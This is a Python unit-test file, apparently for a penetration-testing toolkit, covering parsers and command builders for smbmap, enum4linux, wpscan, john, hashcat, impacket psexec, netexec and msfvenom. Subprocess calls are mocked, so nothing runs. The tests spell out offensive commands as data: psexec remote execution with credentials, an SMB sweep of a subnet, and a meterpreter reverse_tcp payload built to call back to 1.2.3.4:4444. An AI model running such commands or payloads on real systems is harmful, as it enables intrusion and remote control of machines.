"""Testes das novas ferramentas de arsenal (windows, webapp, crack, osint, msfvenom)."""

import unittest
from unittest import mock

from src.tools.windows import (
    _parse_enum4linux_users,
    _parse_smbmap_shares,
    impacket_exec_tool,
    netexec_scan_tool,
)
from src.tools.webapp import _parse_wpscan
from src.tools.crack import _parse_hashcat, _parse_john_show
from src.tools.msf import msfvenom_gen_tool


class TestParsers(unittest.TestCase):
    def test_parse_smbmap_shares(self):
        out = (
            "    Disk     Permissions   Comment\n"
            "    ----     -----------   -------\n"
            "    ADMIN$   NO ACCESS\n"
            "    public   READ, WRITE\n"
            "    IPC$     NO ACCESS\n"
            "    backup   READ ONLY\n"
        )
        shares = {s["name"]: s["permission"] for s in _parse_smbmap_shares(out)}
        self.assertIn("public", shares)
        self.assertIn("backup", shares)
        self.assertNotIn("ADMIN$", shares)  # NO ACCESS é filtrado
        self.assertNotIn("IPC$", shares)

    def test_parse_enum4linux_users(self):
        out = "user:[Administrator] rid:[0x1f4]\nuser:[Guest] rid:[0x1f5]\n"
        users = _parse_enum4linux_users(out)
        self.assertIn("Administrator", users)
        self.assertIn("Guest", users)

    def test_parse_wpscan(self):
        out = (
            "[+] WordPress version 6.5.2 identified (Insecure, released on 2024-04-02).\n"
            "[!] Title: Unauthenticated SQL Injection\n"
        )
        r = _parse_wpscan(out)
        self.assertEqual(r["version"], "6.5.2")
        self.assertTrue(any("Unauthenticated SQL Injection" in v for v in r["vulns"]))

    def test_parse_john_show(self):
        show = "admin:password123\n0 password hashes cracked, 1 left\n"
        self.assertEqual(_parse_john_show(show), [("admin", "password123")])

    def test_parse_hashcat(self):
        out = "b0baee9d234d95dd926439c6a6fcee7e:password123\n"
        creds = _parse_hashcat(out)
        self.assertEqual(creds[0][1], "password123")


class TestCommandBuild(unittest.TestCase):
    def _mock_run(self, mod_path, stdout="", stderr="", returncode=0):
        patcher = mock.patch(mod_path)
        run = patcher.start()
        self.addCleanup(patcher.stop)
        run.return_value = mock.Mock(stdout=stdout, stderr=stderr, returncode=returncode)
        return run

    def test_impacket_exec_psexec(self):
        run = self._mock_run("src.tools.windows.subprocess.run", stdout="[+] exec")
        self._mock_run("src.tools.windows.get_store")
        impacket_exec_tool({"target": "10.0.0.5", "script": "psexec",
                            "username": "admin", "password": "pass", "command": "whoami"})
        cmd = run.call_args[0][0]
        self.assertIn("impacket-psexec", cmd[0])
        self.assertIn("admin:pass@10.0.0.5", cmd)
        self.assertIn("whoami", cmd)

    def test_impacket_exec_invalid_script(self):
        r = impacket_exec_tool({"target": "x", "script": "rm-rf", "username": "u"})
        self.assertIn("ERRO", r)

    def test_netexec_smb(self):
        run = self._mock_run("src.tools.windows.subprocess.run")
        self._mock_run("src.tools.windows.get_store")
        netexec_scan_tool({"target": "10.0.0.0/24", "protocol": "smb"})
        cmd = run.call_args[0][0]
        self.assertEqual(cmd[:3], ["netexec", "smb", "10.0.0.0/24"])
        self.assertIn("--shares", cmd)

    def test_msfvenom_gen(self):
        run = self._mock_run("src.tools.msf.subprocess.run",
                             stdout="Payload size: 200 bytes", returncode=0)
        out = msfvenom_gen_tool({"payload": "linux/x64/meterpreter/reverse_tcp",
                                 "lhost": "1.2.3.4", "lport": "4444"})
        cmd = run.call_args[0][0]
        self.assertEqual(cmd[0], "msfvenom")
        self.assertIn("LHOST=1.2.3.4", cmd)
        self.assertIn("LPORT=4444", cmd)
        self.assertIn("Payload gerado", out)


if __name__ == "__main__":
    unittest.main()
